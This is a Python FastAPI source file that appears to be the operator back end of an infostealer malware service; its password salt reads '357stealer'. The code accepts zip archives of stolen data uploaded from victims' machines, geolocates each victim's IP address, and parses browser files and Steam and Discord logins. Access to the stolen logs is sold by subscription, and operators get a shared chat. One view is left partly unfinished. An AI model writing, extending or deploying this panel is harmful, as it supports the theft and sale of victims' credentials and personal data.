from fastapi import FastAPI, Request, Response
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from fastapi import File, UploadFile, HTTPException
from uvicorn import run 
from sqlite3 import connect
from time import time, ctime
from random import choice
from string import ascii_uppercase
from argon2 import PasswordHasher
from fastapi import WebSocket
from urllib.parse import unquote_plus
from zipfile import ZipFile, ZipInfo
from fastapi.responses import FileResponse
from requests import get
from json import loads



app = FastAPI(debug=True)
con = connect("db.db", isolation_level=None, check_same_thread=False)
cursor = con.cursor()
loginHTML = open("login.html").read()
indexClearHTML = open("indexClear.html").read()
indexHTML = open("index.html").read()
settingHTML = open("setting.html").read()
logAHTML = open("logsA.html").read()
logsHTML = open("logs.html").read()
logNAHTML = open("logA.html").read()
ph = PasswordHasher()
pass_symbols = "qwertyuioplkjhgfdsazxcvbnmQWERTYUIOPLKJHGFDSAZXCVBNM1234567890!@#$%^&*()_-"
username_symbols = "qwertyuioplkjhgfdsazxcvbnmQWERTYUIOPLKJHGFDSAZXCVBNM1234567890_-"
wssClients = {}
THEMES = {
    1: [
        ("BCR", "#393e41"),
        ("1CL", "#8d99ae"),
        ("2CL", "#4f6d7a")
    ],
    2: [
        ("BCR", "#5d576b"),
        ("1CL", "#f1dede"),
        ("2CL", "#d496a7")
    ],
    3: [
        ("BCR", "#e0e2db"),
        ("1CL", "#8d99ae"),
        ("2CL", "#2b2d42")
    ],
    4: [
        ("BCR", "#5d576b"),
        ("1CL", "#f1faee"),
        ("2CL", "#a3d5ff")
    ]
}


def themeSetter(html: str, theme: int):
    res = html
    for color in THEMES[theme]:
        res = res.replace(color[0], color[1])
    return res
def isLoginned(request: Request):
    try:
        sessString = request.cookies['sid']
        cursor.execute("SELECT * FROM sessions WHERE sessionString=?", (sessString,))
        dt = cursor.fetchone()
        if dt is None:
            return False
        cursor.execute("SELECT * FROM users WHERE login=?", (dt[0], ))
        data = cursor.fetchone()
        return data
    except:
        return False
def pass_is_valid(password: str):
    try:
        if len(password) >= 8 and len(password) <= 128:
            for letter in list(password):
                if letter not in pass_symbols:
                    return False
        else: return False
        return True
    except: return True
def username_is_valid(username: str):
    try:
        if len(username) >= 5 and len(username) <= 32:
            for letter in list(username):
                if letter not in username_symbols:
                    return False
        else: return False
        return True
    except: return True
def RandomString(length):
    return ''.join([str(choice(ascii_uppercase)) for _ in range(length)])



@app.get("/log/{logId}")
def log(request: Request, logId: int = None):
    data = isLoginned(request)
    if not data: 
        res = RedirectResponse("/l", 301)
        try:
            res.delete_cookie('sid')
        except:
            ...
        return res
    cursor.execute("SELECT * FROM logs WHERE id=?", (logId,))
    logdata = cursor.fetchone()
    if data[2] is None or data[2] < time():
        res = HTMLResponse(logNAHTML)
    elif logdata[1] == data[0] or data[0] in logdata[4]:
        ChromeCount = 0
        OperaGXCount = 0
        FireFoxCount = 0
        MinecraftCount = 0
        with ZipFile(logdata[3]) as log_zip:
            for file in log_zip.filelist:
                if file.filename.startswith('Chrome'):
                    ChromeCount += 1
                elif file.filename.startswith('Opera'):
                    OperaGXCount += 1
                elif file.filename.startswith('FireFox'):
                    FireFoxCount += 1
                elif file.filename.startswith('Minecraft'):
                    MinecraftCount += 1
            try:
                logjods = log_zip.getinfo("Steam/logins.json")
                SteamInfo = loads(log_zip.read(logjods).decode("utf-8"))
            except:
                SteamInfo = None
            try:
                logjods = log_zip.getinfo("systemInfo.json")
                SystemInfo = loads(log_zip.read(logjods).decode("utf-8"))
            except:
                SystemInfo = None
            try:
                logjods = log_zip.getinfo("Discord/logins.json")
                DiscordInfo = loads(log_zip.read(logjods).decode("utf-8"))
            except:
                DiscordInfo = None
        
    else:
        res = HTMLResponse(logNAHTML)
    return res
    



@app.get("/logs")
def logs(request: Request):
    data = isLoginned(request)
    if not data: 
        res = RedirectResponse("/l", 301)
        try:
            res.delete_cookie('sid')
        except:
            ...
        return res
    if data[2] is None or data[2] < time():
        return HTMLResponse(themeSetter(logAHTML, data[3]))
    else:
        rhtml = logsHTML
        logshtmls = ''
        cursor.execute("SELECT * FROM logs WHERE username=?", (data[0],))
        res = cursor.fetchall()
        for log in res:
            logshtmls += f"""
    <div class="logButton" onclick="window.location.href= '/log/{log[0]}'">
        <img src="https://ipdata.co/flags/{log[5]}.png">
        {log[6]}  
    </div>
    <br>"""
        if logshtmls != "":
            rrr = themeSetter(logsHTML.replace("%LOGS%", logshtmls), data[3])
        else:
            rrr = themeSetter(logsHTML.replace("%LOGS%", "You dont have logs yet"), data[3])
    return HTMLResponse(rrr)



@app.websocket("/ws")
async def ws(websocket: WebSocket):
    await websocket.accept()
    sessString = websocket.cookies['sid']
    cursor.execute("SELECT * FROM sessions WHERE sessionString=?", (sessString,))
    dt = cursor.fetchone()
    if dt is None:
        await websocket.close()
        return 
    sessString = dt[0]
    wssClients[websocket] = sessString
    cursor.execute("SELECT * FROM users WHERE login=?", (dt[0],))
    data = cursor.fetchone()
    while True:
        try:
            text = await websocket.receive_text()
            msgdata = (data[0], unquote_plus(text)[:301], time())
            cursor.execute("INSERT INTO messages VALUES(?,?,?)", msgdata)
            con.commit()
            msgdt = msgdata[1]
            if (msgdt.count("<code>") > msgdt.count("</code>")) or (msgdt.count("<code>") < msgdt.count("</code>")):
                msgdt = msgdt + "</code>" * (abs(msgdt.count("<code>") - msgdt.count("</code>")))
            msgtext = msgdt.replace("<", "&lt;").replace(">", "&gt;").replace("&lt;code&gt;", "<code>").replace("&lt;/code&gt;", "</code>")
            for c, sss in wssClients.items():
                if sss != sessString:
                    await c.send_text(f'''
    <div class="message">
        <a class="highlight">{msgdata[0][:21]}</a> 
        <br>
        {msgtext}
        <a class="msgdate">{ctime(msgdata[-1])[11:19]}</a>
    </div>   
    <br>  <br>     
''')               
                else:
                    await c.send_text(f'''
    <div class="mymessage">
        <a class="highlight">{msgdata[0][:21]} | {ctime(msgdata[-1])[11:19]}</a> 
        <br>
        {msgtext}
        <a class="msgdate">{ctime(msgdata[-1])[11:19]}</a>
    </div>    
    <br>  <br>
''')              
        except:
            wssClients.pop(websocket)
            break


@app.get("/setting")
def setting(request: Request):
    try:
        data = isLoginned(request)
        if not data: 
            res = RedirectResponse("/l", 301)
            try:
                res.delete_cookie('sid')
            except:
                ...
            return res
        if data[2] is None:
            return HTMLResponse(themeSetter(settingHTML.replace("%SUBSCRIBE%", """
        <div id="subs">
            <div class="sub">
                <b>1 week</b> <br><br>
                <img style="width:30%;" src="https://i.imghippo.com/files/m7569c.PNG"><br><br>
                <button class="subbutton" onclick="window.location.href = '/setting/buy/0'">
                    <a class="highlight">Buy</a>
                </button>
            </div>
            <div class="sub">
                <b>1 month</b> <br><br>
                <img style="width:30%;" src="https://i.imghippo.com/files/m7569c.PNG"><br><br>
                <button class="subbutton" onclick="window.location.href = '/setting/buy/1'">
                    <a class="highlight">Buy</a>
                </button>
            </div>
            <div class="sub">
                <b>1 year</b> <br><br>
                <img style="width:30%;" src="https://i.imghippo.com/files/m7569c.PNG"><br><br>
                <button class="subbutton" onclick="window.location.href = '/setting/buy/2'">
                    <a class="highlight">Buy</a>
                </button>
            </div>
        </div>""").replace("%NAME%", data[0]), data[3]))
        else:
            return HTMLResponse(themeSetter(settingHTML.replace("%SUBSCRIBE%", f"""<div style="margin: auto;">Subscription until {ctime(data[2])}</div>""").replace("%NAME%", data[0]), data[3]))
    except Exception as e: print(e)


@app.get('/setting/clearsessions')
def clearsessions(request: Request):
    try:
        data = isLoginned(request)
        if not data:
            res = HTMLResponse(indexClearHTML)
            try:
                res.delete_cookie('sid')
            except:
                ...
            return res
        cursor.execute("SELECT * FROM sessions WHERE sessionString=?", (request.cookies['sid'], ))
        *_, date = cursor.fetchone()
        cursor.execute("SELECT * FROM sessions WHERE username=?", (data[0], ))
        sessions = cursor.fetchall()
        for session in sessions:
            if session[2] > date:
                cursor.execute("DELETE FROM sessions WHERE sessionString=?", (session[1],))
        con.commit()
    except: 
        ...
    return RedirectResponse("/setting")


@app.get("/setting/logout")
def logout(request: Request):
    try:
        data = isLoginned(request)
        if not data:
            res = HTMLResponse(indexClearHTML)
            try:
                res.delete_cookie('sid')
            except:
                ...
            return res
        cursor.execute("DELETE FROM sessions WHERE sessionString=?", (request.cookies['sid'],))
        con.commit()
        res = RedirectResponse("/setting")
        res.delete_cookie('sid')
        return res
    except Exception as e: 
        print(e)
    return RedirectResponse("/setting")


@app.get("/setting/set_theme/{t}")
def set_theme(request: Request, t: int):
    try:
        data = isLoginned(request)
        if not data:
            res = HTMLResponse(indexClearHTML)
            try:
                res.delete_cookie('sid')
            except:
                ...
            return res
        if t not in THEMES:
            raise Exception
        cursor.execute("UPDATE users SET theme=? WHERE login=?", (t, data[0]))
        con.commit()
    except: 
        ...
    return RedirectResponse("/setting")



@app.post('/log')
def logH(request: Request, file: UploadFile = File(...)):
    path = f"logs/{RandomString(64)}.zip"
    try:
        contents = file.file.read()
        with open(path, 'wb') as f:
            f.write(contents)
    except Exception:
        raise HTTPException(status_code=500, detail='Something went wrong')
    file.file.close()
    ip = request.client.host
    res = get(f'https://geolocation-db.com/json/{ip}&position=true')
    country_code = res.json()['country_code'].lower()
    try:
        auth = request.headers['auth']
        if auth:
            cursor.execute("SELECT * FROM users WHERE login=?", (auth,))
            data = cursor.fetchone()
            if data is None:
                owner = None
            elif data[2] is None or data[2] < time():
                owner = None
            else:
                owner = data[2]        
    except:
        owner = None
    cursor.execute("INSERT INTO logs VALUES(?,?,?,?,?,?,?)", (None, owner, time(), path, "", country_code, ip))
    con.commit()


@app.get('/')
def dada_(request: Request):
    try:
        data = isLoginned(request)
        print(data)
        if not data:
            res = HTMLResponse(indexClearHTML)
            try:
                res.delete_cookie('sid')
            except:
                ...
            return res
        else:
            msgHTML = ''
            cursor.execute("SELECT * FROM messages")
            for msgdata in cursor.fetchall():
                msgdt = msgdata[1]
                if (msgdt.count("<code>") > msgdt.count("</code>")) or (msgdt.count("<code>") < msgdt.count("</code>")):
                    msgdt = msgdt + "</code>" * (abs(msgdt.count("<code>") - msgdt.count("</code>")))
                msgtext = msgdt.replace("<", "&lt;").replace(">", "&gt;").replace("&lt;code&gt;", "<code>").replace("&lt;/code&gt;", "</code>")
                if msgdata[0] != data[0]:
                    msgHTML += f'''<div class="message">
        <a class="highlight">{msgdata[0][:21]}</a> 
        <br>
        {msgtext}
        <a class="msgdate">{ctime(msgdata[-1])[11:19]}</a>
    </div>
    <br><br>
    ''' 
                else:
                    msgHTML += f'''<div class="mymessage">
        <a class="highlight">{msgdata[0][:21]}</a> 
        <br>
        {msgtext}
        <a class="msgdate">{ctime(msgdata[-1])[11:19]}</a>
    </div>
    <br><br>
    '''     
            return HTMLResponse(themeSetter(indexHTML.replace("%NAME%", f'<a style="font-size: 3.5vw;" class="highlight">{data[0]}</a>').replace("%MSGS%", msgHTML), data[3]))
    except Exception as e:
        return HTMLResponse(indexClearHTML)


@app.get('/l')
def mlogn(request: Request, u: str = None, p: str = None):
    print(u,p)
    data = isLoginned(request)
    print(data)
    if data: return RedirectResponse('/', 301)
    if username_is_valid(u) and pass_is_valid(p):
        if u is None or p is None:
            return HTMLResponse(loginHTML.replace("<div>ERROR</div>", ""))
        else:
            sessString = RandomString(512)
            cursor.execute("SELECT * FROM users WHERE login=?", (u,))
            data = cursor.fetchone()
            phash = ph.hash(p, salt=b'357stealer')
            if not data is None:
                if phash == data[1]:
                    res = RedirectResponse("/", 301)
                    res.set_cookie('sid', sessString, 999999999999999999999999999999, httponly=True)
                else:
                    return HTMLResponse(loginHTML.replace("<div>ERROR</div>", "<div>Wrong password</div>"))
            else:
                cursor.execute("INSERT INTO users VALUES(?,?,?,?)", (u, phash, None, 1))
                con.commit()
                res = RedirectResponse("/", 301)
                try:
                    res.delete_cookie("sid")
                except: ...
                res.set_cookie('sid', sessString, 999999999999999999999999999999, httponly=True)
                cursor.execute("SELECT * FROM users WHERE login=?", (u,))
                data = cursor.fetchone()
            cursor.execute("INSERT INTO sessions VALUES(?,?,?)", (data[0], sessString, time()))
            con.commit()
            return res
    else:
        return HTMLResponse(loginHTML.replace("<div>ERROR</div>", "<div>Invalid username or password</div>"))





run(app=app, port=444)